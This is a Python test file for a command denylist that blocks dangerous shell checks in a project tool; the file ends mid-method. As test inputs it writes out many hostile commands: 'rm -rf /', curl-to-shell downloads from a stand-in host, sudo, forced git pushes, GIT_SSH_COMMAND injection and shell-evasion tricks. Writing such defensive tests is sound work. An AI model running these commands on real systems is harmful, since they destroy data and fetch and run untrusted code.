"""Contract tests for the check safety gate of tools/pa/prd.py (PRD-045).

The denylist (`check_problems`), the local approval store (`cmd_hash`, `approvals_path`,
`record_approval`, `is_approved`) and the CLI: `verify` reports BLOCKED with exit 3 and
never runs a blocked command, `lint` warns, `approve-check` needs a terminal.
Every test points PA_APPROVED_CHECKS into a temp dir, never the real allowlist.
"""
import hashlib
import io
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

HERE = Path(__file__).resolve().parent
SCRIPT = HERE.parent / "prd.py"
sys.path.insert(0, str(HERE.parent))

import prd  # noqa: E402

ROOT = str(HERE.parent.parent.parent)  # the real repo: for tracked scripts and shipped PRDs
# A fixed root outside every temp dir: a checkout under /tmp must not change the verdicts
# (there the repo's parent would be "outside", not temp). No git repo exists there, so
# nothing counts as tracked.
FIXED = "/opt/pa-gate-root"


def blocked(cmd, root=FIXED):
    return prd.check_problems(cmd, root)


def checks_md(*checks, front=True):
    fm = ("---\nid: PRD-099\nstatus: draft\nclass: S\ntype: tooling\nrisk: low\nneeds: []\n"
          "fixes: []\ntouch: [a]\ncreated: 2026-12-09\n---\n\n# PRD 99\n\n## Checks\n")
    body = "```json\n" + json.dumps({"checks": list(checks)}) + "\n```\n"
    return (fm if front else "") + body


class SafetyCase(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp()).resolve()
        self.allow = self.tmp / "allow.json"
        # R3 reads the gate's own HOME and TMPDIR: pin plain values, whatever the account
        self.env = mock.patch.dict(os.environ, {"PA_APPROVED_CHECKS": str(self.allow),
                                                "HOME": "/tmp/pa-gate-home",
                                                "TMPDIR": "/tmp/pa-gate-tmp"})
        self.env.start()

    def tearDown(self):
        self.env.stop()
        shutil.rmtree(str(self.tmp), ignore_errors=True)

    def assertBlocked(self, *cmds, root=FIXED):
        for cmd in cmds:
            self.assertTrue(blocked(cmd, root), "not blocked: %r" % cmd)

    def assertAllowed(self, *cmds, root=FIXED):
        for cmd in cmds:
            self.assertEqual(blocked(cmd, root), [], "wrongly blocked: %r" % cmd)

    def cli(self, *args, stdin=subprocess.DEVNULL):
        env = dict(os.environ, PA_APPROVED_CHECKS=str(self.allow))
        return subprocess.run([sys.executable, str(SCRIPT)] + [str(a) for a in args],
                              stdin=stdin, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                              universal_newlines=True, env=env)

    def prd_file(self, *checks, name="099_x.md"):
        path = self.tmp / name
        path.write_text(checks_md(*checks), encoding="utf-8")
        return path


class Denylist(SafetyCase):
    def test_privilege_commands(self):
        self.assertBlocked("sudo ls", "doas true", "su -c id root", "echo ok && sudo true",
                           "FOO=1 sudo true", "env sudo true", "if true; then sudo ls; fi")
        self.assertAllowed("echo sudo", "ls sudoers.md")

    def test_rm_outside_or_of_the_repo_root(self):
        self.assertBlocked("rm -rf /", "rm -rf ~/x", "rm -r ../x", "rm -rf .", "rm -f $HOME/a",
                           "rm -rf .git", "rm x /etc/passwd", "rm -fR ./")
        self.assertAllowed("rm -rf /tmp/x", "rm -rf build", "rm -f out.txt",
                           "rm -rf /private/tmp/pa", "rm -f $TMPDIR/x", "rm -f ${TMPDIR}/x")

    def test_download_piped_to_a_shell(self):
        self.assertBlocked("curl http://x.test/a.sh | sh", "wget -qO- http://x.test | bash",
                           "bash <(curl -s http://x.test)", 'eval "$(curl -s http://x.test)"',
                           "curl -s x.test | python3 -")
        self.assertAllowed("grep -q curl install.sh")

    def test_git_destructive(self):
        self.assertBlocked("git push origin main", "git reset --hard HEAD~1", "git clean -fd",
                           "git clean -xdf", "git clean --force", "git checkout -- .",
                           "git -C . push")
        self.assertAllowed("git diff --quiet", "git log -1 --oneline", "git checkout main",
                           "git clean -n", "git reset HEAD a", "git status --short")

    def test_recursive_permissions(self):
        self.assertBlocked("chmod -R 777 .", "chown -R root /x", "chgrp --recursive staff .")
        self.assertAllowed("chmod +x scripts/a.sh", "chmod 644 a.txt")

    def test_dd_and_mkfs(self):
        self.assertBlocked("dd if=/dev/zero of=x bs=1 count=1", "mkfs.ext4 /dev/x", "mkfs /dev/x")
        self.assertAllowed("echo dd", "ls mkfs")

    def test_redirect_outside(self):
        self.assertBlocked("echo hi > /etc/hosts", "echo hi >> ~/.bashrc", "ls &> /etc/x",
                           "echo x 2> ../log")
        self.assertAllowed("echo hi > out.txt", "echo hi > /tmp/o", "ls 2>&1 >/dev/null",
                           "ls > /dev/null 2>&1", "echo x >&2", "cat < /etc/hosts")

    def test_writing_commands_outside(self):
        self.assertBlocked("echo hi | tee /etc/hosts", "cp a /etc/b", "mv a ../b",
                           "touch ~/x", "mkdir -p /opt/x", "ln -s a /usr/local/bin/a",
                           "sed -i '' s/a/b/ /etc/hosts", "perl -pi -e s/a/b/ ../x")
        self.assertAllowed("cp a b", "mkdir -p build/x", "touch /tmp/x",
                           "sed -i '' s/a/b/ README.md", "sed -n 1,5p /etc/hosts")

    def test_network(self):
        self.assertBlocked("curl http://x.test", "wget x.test", "ssh host ls", "nc -l 1",
                           "rsync a host:b", "gh pr list", "git clone http://x.test/r",
                           "git fetch origin", "git pull", "git ls-remote origin",
                           "git remote update", "npm install x", "pip3 install x",
                           "brew install x", "cargo install x", "yarn add x")
        self.assertAllowed("pip list", "npm test", "git remote -v", "bun run build")

    def test_process_control(self):
        self.assertBlocked("kill -9 1", "pkill x", "killall x", "launchctl unload x",
                           "crontab -r")
        self.assertAllowed("echo kill", "grep -q launchctl a.md")

    def test_grep_patterns_are_never_scanned(self):
        self.assertAllowed("grep -q 'git push' README.md", "grep -q 'sudo rm -rf /' a.md",
                           "awk '/^## 9/,0' f | grep -q review",
                           "test -f a && ! grep -q b c", "grep -q '$(sudo x)' f")

    def test_heredoc_body_is_data_unless_fed_to_a_shell(self):
        self.assertAllowed("python3 - <<'X'\nrm -rf /\nsudo true\nX",
                           "cat <<EOF > out.txt\ngit push\nEOF")
        self.assertBlocked("bash <<'X'\nsudo true\nX", "sh <<EOF\nrm -rf /\nEOF")

    def test_mktemp_variable_counts_as_inside(self):
        self.assertAllowed('d=$(mktemp -d) && touch "$d/f" && rm -rf "$d"',
                           "d=`mktemp -d`; rm -rf $d", "d=/tmp/pa; rm -rf $d/x",
                           't=$TMPDIR/x; rm -rf "$t"')
        self.assertBlocked('d=$(pwd); rm -rf "$d"', "rm -rf $UNSET/x")

    def test_recursion_into_shells_eval_and_substitutions(self):
        self.assertBlocked('bash -c "rm -rf /"', "sh -c 'git push'", "zsh -lc 'sudo x'",
                           "eval 'git push'", "echo $(sudo true)", "echo `git push`",
                           "x=$(curl -s x.test)")
        self.assertAllowed('bash -c "echo ok"', "echo $(git rev-parse HEAD)")

    def test_repo_idioms_stay_allowed(self):
        self.assertAllowed("bash scripts/run_tests.sh", root=ROOT)
        self.assertAllowed("python3 tools/pa/prd.py verify x --red",
                           "cd tools/pa/tests && python3 -m unittest test_prd 2>&1 | tail -3",
                           "test $(grep -c 'def test_' a.py) -ge 15",
                           "python3 scripts/validate_dependencies.py --errors-only")

    def test_unparseable_command_fails_closed(self):
        for cmd in ("echo 'unterminated", 'echo "x', "echo $(ls"):
            reasons = blocked(cmd)
            self.assertTrue(reasons, cmd)
            self.assertIn("cannot analyse", reasons[0])


class FixRound1(SafetyCase):
    """Review findings F1-F11 of fix round 1: cd, parser differentials, command words,
    protected paths, variable tracking, wrappers, git, shells, false positives."""

    def test_cd_outside_blocks_and_moves_the_base(self):
        self.assertBlocked("cd .. && touch x", "cd ~ && rm -rf Documents", "cd / && rm -rf etc",
                           '(cd "$HOME" && rm -rf x)', "cd && ls", "cd - && ls",
                           "pushd /etc && ls", "cd $UNSET && ls")
        self.assertAllowed("cd tools/pa/tests && python3 -m unittest test_prd 2>&1 | tail -3",
                           "d=$(mktemp -d) && cd $d && touch x && rm -rf x")
        self.assertBlocked("d=$(mktemp -d) && cd $d && rm -rf ../../x",
                           "cd tools && rm -rf ../../x")

    def test_parser_differentials_fail_closed(self):
        cannot = ["cat <<'A B'\nx\nA B", "echo $'\\x41'", 'echo $"x"', "echo {1..3}",
                  "function f { ls; }", "coproc ls", "a+=x ls", "a[0]=x ls", "(( i++ ))",
                  "cat <<EOF\nno end"]
        for cmd in cannot:
            self.assertIn("cannot analyse", " ".join(blocked(cmd)), cmd)
        self.assertBlocked("echo \"<<EOF\"\nrm -rf /\nEOF", "cat <<EOF\n$(rm -rf ~)\nEOF",
                           "cat <<EOF\n`git push`\nEOF", "touch a\\ #b /etc/x",
                           "touch ';' ../outside", "rm -rf {build,/etc}")
        self.assertAllowed("cat <<'EOF'\n$(rm -rf ~)\nEOF", "echo a\\ #b",
                           "for f in a/{b,c}/*.md; do head -1 $f; done", "mkdir -p x/{a,b}")

    def test_command_word_must_be_a_plain_literal(self):
        for cmd in ("$X /etc", "$(echo rm) -rf x", "r* x", "{rm,ls} x"):
            self.assertIn("cannot analyse", " ".join(blocked(cmd)), cmd)
        self.assertBlocked("RM -rf ~", "CURL x.test", "/bin/rm -rf ~", "Sudo ls")

    def test_wrappers_options_xargs_trap_eval(self):
        self.assertBlocked("env -u X rm -rf ~", "env -S 'rm -rf ~'", "exec -a x rm -rf ~",
                           "xargs -I{} rm -rf {}", "xargs -n 1 rm", "ls | xargs touch",
                           "trap 'rm -rf ~' EXIT", 'eval "$X"', "timeout 5 rm -rf ~",
                           "caffeinate -i rm -rf ~", "stdbuf -oL rm -rf ~",
                           "nice -n 5 rm -rf ~", "nohup rm -rf ~", "command rm -rf ~",
                           "builtin eval 'git push'")
        self.assertAllowed("xargs grep -l x", "time -p ls", "nice -n 5 ls", "command -v git",
                           "timeout 10 python3 x.py",
                           "d=$(mktemp -d); trap 'rm -rf \"$d\"' EXIT; touch $d/x")

    def test_git_dir_and_the_allowlist_are_protected(self):
        self.assertBlocked("rm -rf .git/hooks", "echo x > .git/hooks/pre-commit",
                           "cp a .git/config", "echo x > %s" % self.allow,
                           "touch .git/pa-approved-checks.json")

    def test_variable_tracking_is_sound(self):
        self.assertBlocked("d=/tmp/x; d=/etc; rm -rf $d", "for d in /etc; do rm -rf $d; done",
                           "read d; rm -rf $d", "TMPDIR=/etc; rm -rf $TMPDIR/x",
                           "export TMPDIR=/; rm -rf $TMPDIR", "d=/tmp/../etc; rm -rf $d",
                           "d=/tmpfoo; rm -rf $d", "d=$(mktemp -d; echo /etc); rm -rf $d",
                           "rm -rf /tmp/../etc", "rm -rf $d; d=$(mktemp -d)",
                           "d=/tmp/x rm -rf $d/y")
        self.assertAllowed("T=${TMPDIR:-/tmp}/x; rm -rf $T", 'touch "$PWD/a"',
                           "export d=$(mktemp -d); rm -rf $d")

    def test_find_shred_unlink_and_git_extras(self):
        self.assertBlocked("find . -delete", "find . -name x -exec rm {} ;", "shred x",
                           "unlink /etc/x", "git -c alias.st='!rm -rf ~' st",
                           "git -c core.hooksPath=/x commit", "GIT_EXTERNAL_DIFF=x git diff",
                           "env GIT_SSH_COMMAND=x git status", "git reset --har",
                           "git clean --forc", "git checkout ./-f", "git checkout .",
                           "git checkout HEAD a.txt", "git restore .", "git stash -u",
                           "git branch -D x", "git branch -f x", "git update-ref -d refs/x",
                           "git worktree remove --force x", "git rm -r x", "git send-pack x",
                           "git config --global user.name x", "git config core.hooksPath x",
                           "sed -i '' s/a/b/ $HOME/.zshrc", "git clone -u 'rm x' . /tmp/r")
        self.assertAllowed("find . -name '*.md'", "git stash list", "git branch -d x",
                           "git checkout -q --detach 6fefd02", "git checkout -b x",
                           "git -c user.name=x commit -m y", "git rm --cached a")

    def test_shell_input_must_be_readable(self):
        self.assertBlocked("cat x | sh", "echo ls | bash", 'bash <<< "$X"', "source /dev/stdin",
                           "bash /tmp/x.sh", "bash -s", "dash -c 'rm -rf ~'",
                           "ksh -c 'rm -rf ~'", "bash <<'X'\ngit push\nX", "bash <<< 'git push'",
                           "source ~/.profile", 'bash -c "$X"')
        self.assertAllowed("bash scripts/run_tests.sh", root=ROOT)
        self.assertAllowed("bash <<< 'echo ok'",
                           "python3 - <<'PY'\nimport os\nPY", "bash -c 'echo ok'")

    def test_false_positives_of_round_1_are_gone(self):
        self.assertAllowed("grep -q '<<EOF' f", "echo $((1<<3))", "grep -q '>' f",
                           "[[ $a > b ]]", "git push /tmp/r main", "git fetch ./x",
                           "d=$(mktemp -d) && git clone -q . $d/r && cd $d/r && "
                           "echo x > .poweragents/c.json")
        self.assertAllowed("R=$PWD; d=$(mktemp -d); cd $d && zsh $R/scripts/run_tests.sh",
                           root=ROOT)
        self.assertBlocked("git push origin main", "git pull", "git clone https://x.test/y",
                           "git push ../other", "git fetch", "git clone host:repo")

    def test_security_review_of_round_1(self):
        self.assertBlocked("rm -rf .*", "rm -rf .g*/hooks", "rm -rf .GIT/hooks",
                           "echo x > .Git/config", "export GIT_SSH_COMMAND=x; git status",
                           "declare GIT_EXTERNAL_DIFF=x", "git -c include.path=/x st",
                           "git -c filter.a.clean=x add .", "git config include.path x",
                           "IFS=/; d=$(mktemp -d); rm -rf $d", "shopt -s dotglob; rm -rf *",
                           "git config -f x --get a", "git config --file .git/config a.b c",
                           "git config --blob x user.name", "shopt -qs dotglob",
                           "setopt glob_dots", "set -o noglob x", "GLOBIGNORE=x; rm -rf *",
                           "export GIT_SSH_COMMAND", "read GIT_SSH_COMMAND",
                           "printf -v GIT_EDITOR x", "bash -c 'read GIT_SSH_COMMAND'",
                           "if true; then export GIT_EDITOR; fi", "env read GIT_PAGER",
                           "bash -c 'GLOBIGNORE=x; ls'", "declare -n r=x", "set -f",
                           "set -a", "set -o noclobber", "set +o posix",
                           "export GIT_SSH_COMMAND+=x", "declare GIT_EDITOR[0]=x",
                           "local GIT_PAGER+=x", 'export GIT_SSH_COMMAND+="$x"',
                           'export GIT_EDITOR="$x"', "export GIT_PAGER=$(echo x)",
                           'declare GIT_SSH[0]="$x"', 'export GIT_"SSH_COMMAND"=x',
                           "declare G'IT_PAGER'=x", 'export GIT_$X=y', 'export "$N"=y')
        self.assertAllowed("rm -rf build/*", "rm -rf *.pyc", "git config user.email t@x",
                           "git config --get core.hooksPath", "d=$(mktemp -d); rm -rf $d/*",
                           "set -euo pipefail", "git config --global --get user.name",
                           "set -e", "set -x", "set -- a b", "set +e",
                           'export "PATH"="$PATH:/x"', 'export A="$x"', "read -r line")

    def test_shipped_prds_are_never_blocked(self):
        prd_dir = Path(ROOT) / "product/prd"
        files = [p for p in prd.numbered_files(prd_dir)
                 if prd.file_number(p) in (27, 29, 33, 35, 40, 41, 42, 43, 44)]
        self.assertGreaterEqual(len(files), 7)
        for path in files:
            self.assertEqual(prd.blocked_checks(path, ROOT), [], path.name)


class FixRound2(SafetyCase):
    """Review findings of fix round 2: N1-N4, N6, F3-F8."""

    def test_n1_shell_options_with_an_argument_before_c(self):
        for pre in ("bash -o pipefail -c", "bash -euo pipefail -c", "bash -eo pipefail -c",
                    "sh -o errexit -c", "zsh -o pipefail -c", "env bash -o pipefail -c",
                    "bash -O extglob -c", "bash +o posix -c", "bash --rcfile x -c",
                    "bash --init-file x -c", "bash -c --", "bash -euo pipefail -c --"):
            self.assertBlocked("%s 'rm -rf /'" % pre)
            self.assertAllowed("%s 'grep -q x README.md'" % pre)
        self.assertBlocked('bash -o pipefail -c "$X"', "bash -c", "bash -euo pipefail -c $X")

    def test_f8_assignment_trusted_only_where_it_surely_ran(self):
        self.assertBlocked("true && D=/tmp/x; rm -rf $D", "false || D=/tmp/x; rm -rf $D",
                           "true || D=/tmp/x && rm -rf $D", "(D=/tmp/x); rm -rf $D",
                           "echo | D=/tmp/x; rm -rf $D", "D=/tmp/x | cat; rm -rf $D",
                           "D=/tmp/x & rm -rf $D", "D=/tmp/x && true & rm -rf $D",
                           "case a in a) D=/tmp/x;; esac; rm -rf $D",
                           "for i in 1; do D=/tmp/x; done; rm -rf $D",
                           "if true; then D=/tmp/x; fi; rm -rf $D",
                           "true && export D=/tmp/x; rm -rf $D",
                           "false && D=/tmp/x || rm -rf $D/y",
                           "test -f a && d=$(mktemp -d) || rm -rf $d/y")
        self.assertAllowed("D=/tmp/x; rm -rf $D", "true && D=/tmp/x && rm -rf $D",
                           "d=$(mktemp -d) && touch $d/f && rm -rf $d")

    def test_f5_scripts_must_be_tracked_and_not_written_by_the_check(self):
        self.assertBlocked("printf x > t.sh && bash t.sh", "cat > t.sh <<'E'\nls\nE\nbash t.sh",
                           "chmod +x t.sh && ./t.sh",
                           "echo x >> scripts/run_tests.sh; bash scripts/run_tests.sh",
                           "cp a scripts/run_tests.sh; bash scripts/run_tests.sh",
                           "ln -s /bin/rm scripts/run_tests.sh; bash scripts/run_tests.sh",
                           "mv a scripts/run_tests.sh && sh scripts/run_tests.sh",
                           "bash scripts/run_tests.sh; echo x > scripts/run_tests.sh",
                           "sed -i '' s/a/b/ scripts/run_tests.sh; . scripts/run_tests.sh",
                           "cp x scripts/; bash scripts/run_tests.sh",
                           "cp -R x %s/scripts; bash scripts/run_tests.sh" % ROOT, root=ROOT)
        self.assertAllowed("bash scripts/run_tests.sh", "./scripts/run_tests.sh",
                           "bash -euo pipefail scripts/run_tests.sh", "/usr/bin/env true",
                           "bash scripts/not-tracked.sh", "./scripts/not-tracked.sh",
                           "tools/x/run", root=ROOT)  # they do not exist (PRD-048 R2)
        self.assertBlocked("fish -c ls", "csh -c ls", "tcsh -c ls", "pwsh -c ls",
                           "powershell -c ls", "ash -c 'rm -rf /'", "busybox sh -c 'rm -rf /'")

    def test_f3_shell_under_xargs_is_blocked(self):
        self.assertBlocked("ls | xargs -I{} sh -c 'cat {}'", "ls | xargs -J % bash -c 'cat %'",
                           "ls | xargs sh -c 'echo $0'", "ls | parallel sh -c 'cat {}'")

    def test_f6a_wrappers(self):
        for w in ("gtimeout 5", "ionice -c3", "setsid", "flock /tmp/l", "arch -arm64",
                  "watch -n 1", "parallel", "busybox"):
            self.assertBlocked("%s rm -rf /" % w)
        self.assertAllowed("gtimeout 5 ls", "setsid ls", "arch -arm64 ls")

    def test_f6b_installers(self):
        self.assertBlocked("npm ci", "python3 -m pip install x", "python -m pip install -r r",
                           "npx foo", "yarn", "pnpm dlx foo", "bunx foo", "uvx foo",
                           "uv pip install x", "pipx install x", "pipx run x", "uv tool install x", "poetry install",
                           "go install x@latest", "apt install x", "apt-get install -y x",
                           "brew install x", "brew upgrade")
        self.assertAllowed("yarn test", "npm test", "python3 -m pip list", "uv run x.py",
                           "go test ./...", "poetry run pytest")

    def test_f6c_temp_root_itself_is_never_deleted(self):
        self.assertBlocked("rm -rf /tmp", "rm -rf /tmp/", "rm -rf /tmp/*", "rm -rf /private/tmp",
                           "rm -rf /var/folders/*", "rm -rf /var/folders/ab/cd/T",
                           "rm -rf $TMPDIR", 'rm -rf "$TMPDIR"/*', "rm -rf ${TMPDIR:-/tmp}",
                           "d=$(mktemp -d); rm -rf $(dirname $d)", "d=$(mktemp -d); rm -rf $d/..")
        self.assertAllowed("rm -rf /tmp/x", "rm -rf $TMPDIR/x", "d=$(mktemp -d); rm -rf $d",
                           "rm -rf /var/folders/ab/cd/T/x")

    def test_f7_local_push_or_fetch_that_moves_refs(self):
        self.assertBlocked("git push --force . HEAD:refs/heads/main", "git push . :main",
                           "git push . --delete main", "git fetch . x:main",
                           "git push . +HEAD:main", "git push -f . x", "git fetch . +x:y",
                           "git push $PWD x:main")
        self.assertAllowed("git fetch .", "git push /tmp/r main", "git fetch ./x")

    def test_n2_dollar_before_a_closing_quote_is_literal(self):
        self.assertAllowed('grep -q "^status: shipped$" f', 'grep -E "(a|b)$" f',
                           "cat <<EOF > out.txt\nend$\nEOF", 'echo "a$"')
        self.assertIn("cannot analyse", " ".join(blocked('echo $"x"')))

    def test_n3_expansion_name_rule_only_in_name_positions(self):
        self.assertAllowed('printf "%s" GIT_$X', 'printf -v out "%s" GIT_$X',
                           'read -r -p "GIT_$X" line', 'echo GIT_$X')
        self.assertBlocked("printf -v GIT_$X y", "read GIT_$X", "export GIT_$X=y",
                           "mapfile -t GIT_$X", "getopts ab GIT_$X", 'declare -p "$X"')

    def test_n4_a_checkout_under_a_temp_dir(self):
        root = "/tmp/pa-gate-w/repo"
        for cmd in ("rm -rf /tmp/pa-gate-w", "rm -rf ..", "echo x > /tmp/pa-gate-w/f",
                    "rm -rf /tmp/pa-gate-w/other", "rm -rf /tmp/pa-gate-w/repo",
                    "rm -rf /private/tmp/pa-gate-w/repo"):
            self.assertTrue(blocked(cmd, root), cmd)
        self.assertEqual(blocked("echo x > /tmp/elsewhere/f", root), [])

    def test_f4_approve_check_and_the_real_allowlist(self):
        self.assertBlocked("python3 tools/pa/prd.py approve-check x.md",
                           "python3 prd.py approve-check --id AC1 x.md",
                           "tools/pa/prd.py approve-check x.md")
        common = subprocess.run(["git", "-C", ROOT, "rev-parse", "--path-format=absolute",
                                 "--git-common-dir"], stdout=subprocess.PIPE,
                                universal_newlines=True).stdout.strip()
        self.assertBlocked("echo x > %s/pa-approved-checks.json" % common,
                           "rm -f %s/pa-approved-checks.json" % common, root=ROOT)

    def test_n6_over_blocks_trimmed(self):
        self.assertAllowed("case $x in a) echo a;; *) echo b;; esac",
                           "case $x in\n a|b) echo a ;;\n *) echo b\nesac",
                           "d=$(mktemp -d -t pa); rm -rf $d",
                           "d=$(mktemp -d /tmp/pa.XXXXXX); rm -rf $d",
                           'd=$(mktemp -d "${TMPDIR:-/tmp}/pa.XXXXXX"); rm -rf "$d"',
                           "find . -name '*.md' -exec grep -l x {} +",
                           "find tools -type f -exec wc -l {} ;")
        self.assertBlocked("find / -exec grep x {} +", "find . -exec rm {} +",
                           "find . -execdir sh -c 'rm x' ;", "find . -ok rm {} ;",
                           "d=$(mktemp -d x.XXXX); rm -rf $d",
                           "case $x in $(rm -rf /)) echo;; esac")


    def test_security_review_of_round_2(self):
        self.assertBlocked('"case" x in a | rm -rf / ) ;; esac', "/opt/tool/bin/x",
                           "find . -exec ./grep x {} +", "watch 'rm -rf /'", "ls | parallel rm",
                           "busybox hush -c 'rm -rf /'", "mksh -c ls", "find . -fprint0 /etc/x",
                           "TMPDIR=/; d=$(mktemp -d); rm -rf $d",
                           "TMPDIR=/; d=$(mktemp -d -t x); rm -rf $d", "rm -rf //tmp")
        self.assertBlocked("%s/scripts/x.sh" % ROOT.upper(), root=ROOT)
        d = tempfile.mkdtemp(dir=str(self.tmp))  # an existing untracked file (PRD-048 R2)
        subprocess.run(["git", "init", "-q", d], check=True)
        Path(d, "x.sh").write_text("true\n", encoding="utf-8")
        self.assertBlocked("//%s/x.sh" % d.lstrip("/"), root=d)
        self.assertAllowed("/usr/bin/env true", "/bin/ls", "/opt/homebrew/bin/jq . a.json")


class FollowUps(SafetyCase):
    """PRD-048: the findings left open by the round-2 review of PRD-045."""

    def repo(self, files=(), tracked=()):
        """A fresh temp git repo (its own `_REPO` cache key); all files are written and
        added before the gate first reads it."""
        d = Path(tempfile.mkdtemp(dir=str(self.tmp)))
        subprocess.run(["git", "init", "-q", str(d)], check=True)
        for name in tuple(files) + tuple(tracked):
            (d / name).parent.mkdir(parents=True, exist_ok=True)
            (d / name).write_text("true\n", encoding="utf-8")
        if tracked:
            subprocess.run(["git", "-C", str(d), "add"] + list(tracked), check=True)
        return str(d)

    def test_f8_newline_after_list_operator(self):
        self.assertBlocked("test -d x &&\nd=build\nrm -rf $d/", "test -d x ||\nd=build\nrm -rf $d/",
                           "test -d x |\nd=build\nrm -rf $d/", "test -d x |&\nd=build\nrm -rf $d/",
                           "test -d x &&\n\nd=build\nrm -rf $d/",
                           "test -d x && # why\nd=build\nrm -rf $d/")
        self.assertAllowed("test -d x &&\nd=build &&\nrm -rf $d/", "d=build\nrm -rf $d/",
                           "test -d x && d=build && rm -rf $d/",
                           "cat <<X |\ntext\nX\ngrep -q text")

    def test_f8_case_after_block_keywords(self):
        for head, tail in (("for i in 1; do ", "; done"), ("if true; then ", "; fi"),
                           ("if false; then true; else ", "; fi"), ("{ ", "; }"),
                           ("while true; do ", "; done"), ("until false; do ", "; done")):
            self.assertAllowed(head + "case $i in sudo|su) echo a;; esac" + tail)
            self.assertBlocked(head + "case $i in x) rm -rf /;; esac" + tail)
        self.assertBlocked("if true; then case x in x) d=build;; esac; fi; rm -rf $d/",
                           "{ case x in x) true;; esac; d=build; }; rm -rf $d/")

    def test_r1_c_text_and_stdin_trust_only_exported(self):
        self.assertBlocked("d=build; bash -c 'rm -rf $d/'", "d=build; sh -c 'rm -rf $d/'",
                           "d=build; bash <<'X'\nrm -rf $d/\nX", "d=build; bash <<X\nrm -rf $d/\nX",
                           "d=build; bash <<< 'rm -rf $d/'",
                           "d=$(mktemp -d); bash -c 'rm -rf $d/x'",
                           "d=build; export d; bash -c 'rm -rf $d/'",
                           "true && export d=build; bash -c 'rm -rf $d/'",
                           "export -n d=build; bash -c 'rm -rf $d/'",
                           "export d=build; env -i bash -c 'rm -rf $d/'",
                           "export d=build; env -u d bash -c 'rm -rf $d/'",
                           "export d=build; exec -c bash -c 'rm -rf $d/'",
                           "d=build exec -c bash -c 'rm -rf $d/'",
                           "export d=build; uv run --env-file x bash -c 'rm -rf $d/'",
                           "export d=build; bash -c 'd=/; rm -rf $d/'",
                           "d=build bash -c 'd=/; rm -rf $d/'", "d=/etc bash -c 'rm -rf $d/'",
                           "d=build true; bash -c 'rm -rf $d/'",
                           "d=build; echo 'rm -rf $d/' | bash")
        self.assertAllowed("export d=build; bash -c 'rm -rf $d/'", "d=build bash -c 'rm -rf $d/'",
                           "export d=build; bash <<'X'\nrm -rf $d/\nX",
                           "export d=build; bash <<< 'rm -rf $d/'",
                           "d=build bash <<< 'rm -rf $d/'", "env d=build bash -c 'rm -rf $d/'",
                           "d=build; bash -c 'echo ok'", "d=build; rm -rf $d/",
                           "d=build; eval 'rm -rf $d/'", "bash -c 'rm -rf $TMPDIR/x'")

    def test_r2_missing_script_is_not_dangerous(self):
        d = self.repo(files=("new.sh",), tracked=("ok.sh",))
        self.assertAllowed("bash ok.sh", "bash missing.sh", "bash scripts/missing.sh",
                           "./missing.sh", ". missing.sh", root=d)
        self.assertBlocked("bash new.sh", "./new.sh", "echo x > missing.sh; bash missing.sh",
                           "bash missing.sh; echo x > missing.sh",
                           "cp ok.sh missing.sh && bash missing.sh",
                           "echo x > Missing.sh; bash missing.sh", "cp ok.sh . && bash missing.sh",
                           "chmod +x missing.sh && ./missing.sh", "bash n*.sh",
                           "bash /tmp/pa048-missing.sh", "bash ../missing.sh", "bash $X/a.sh",
                           "//%s/new.sh" % d.lstrip("/"), root=d)

    def test_r2_cd_resolves_against_its_dir(self):
        self.assertAllowed("cd scripts && bash run_tests.sh", root=ROOT)
        d = self.repo(files=("sub/loose.sh", "run.sh"), tracked=("sub/run.sh",))
        self.assertAllowed("cd sub && bash run.sh", "cd sub &&\nbash run.sh",
                           "true && cd sub && bash run.sh", root=d)
        self.assertBlocked("cd sub && bash loose.sh", "bash run.sh", root=d)
        # wherever the cd may not have happened, the untracked root copy still counts
        self.assertBlocked("cd nosuch; bash run.sh", "cd sub; bash run.sh",
                           "cd nosuch && true; bash run.sh", "false && cd sub; bash run.sh",
                           "cd sub && true || bash run.sh", "cd sub || bash run.sh",
                           "(cd sub); bash run.sh", "(cd sub && true) && bash run.sh",
                           "! cd sub && bash run.sh", "env cd sub && bash run.sh",
                           "cd sub | cat && bash run.sh",
                           "if cd sub; then true; fi; bash run.sh",
                           "for i in; do cd sub; done && bash run.sh", root=d)
        self.assertBlocked("d=$(mktemp -d) && cd $d && rm -rf ../x",
                           "cd $TMPDIR && rm -rf ../x", "cd sub && rm -rf ../..", root=d)
        self.assertAllowed("d=$(mktemp -d) && cd $d && mkdir r && cd r && rm -rf ../r", root=d)

    def test_r2_red_run_is_a_plain_fail(self):
        d = self.repo()
        path = self.prd_file({"id": "AC1", "ac": "x", "cmd": "bash scripts/new.sh"})
        r = self.cli("verify", path, "--red", "--root", d)
        self.assertIn("AC1=FAIL", r.stdout)
        self.assertNotIn("BLOCKED", r.stdout)
        self.assertNotEqual(r.returncode, 3)

    def test_r3_mktemp_unresolvable_dir(self):
        self.assertBlocked("d=$(mktemp -p ~) && echo hi > $d/x",
                           "d=$(mktemp -d -p $UNSET_DIR) && echo hi > $d/x",
                           'd=$(mktemp -p "$HOME") && echo hi > $d/x',
                           "d=$(mktemp -d --tmpdir=$UNSET_DIR) && echo hi > $d/x",
                           "d=$(mktemp -d --tmpdir $UNSET_DIR) && echo hi > $d/x",
                           "d=$(mktemp -p ../x) && echo hi > $d/x",
                           "d=$(mktemp -p ~ /tmp/a.XXXX) && echo hi > $d")
        self.assertAllowed("d=$(mktemp -d -p /tmp) && echo hi > $d/x",
                           "d=$(mktemp -p /tmp) && echo hi > $d/x",
                           "d=$(mktemp -d --tmpdir=/tmp) && echo hi > $d/x",
                           "d=$(mktemp -d) && echo hi > $d/x",
                           "d=$(mktemp -d -t pa) && echo hi > $d/x")

    def test_uv_run_is_a_wrapper(self):
        self.assertBlocked("uv run rm -rf /", "uv run -- sudo true",
                           "uv run --with pytest git push origin main",
                           "uv run --python 3.12 rm -rf ~/x", "uv run -p3.12 rm -rf /",
                           "uv run --with=pytest -q rm -rf /", "uv run --no-such-option python3 x.py",
                           "uv run", "uv run --", "uv run --no-sync", "uv run --with",
                           "uv run pip install x", "uv run --directory /etc rm -rf x",
                           "uv run --directory=$X true", "uv tool install x", "uvx ruff",
                           "uv pip install x")
        self.assertAllowed("uv run python3 x.py", "uv run --with pytest pytest -q",
                           "uv run --python 3.12 python3 -m unittest",
                           "uv run --no-sync python3 x.py", "uv run -- python3 x.py",
                           "uv run --frozen --locked --isolated --no-project --offline -qv true",
                           "uv run --directory tools python3 x.py", "uv --version")

    def test_checks_of_prd_025_plus_are_not_blocked(self):
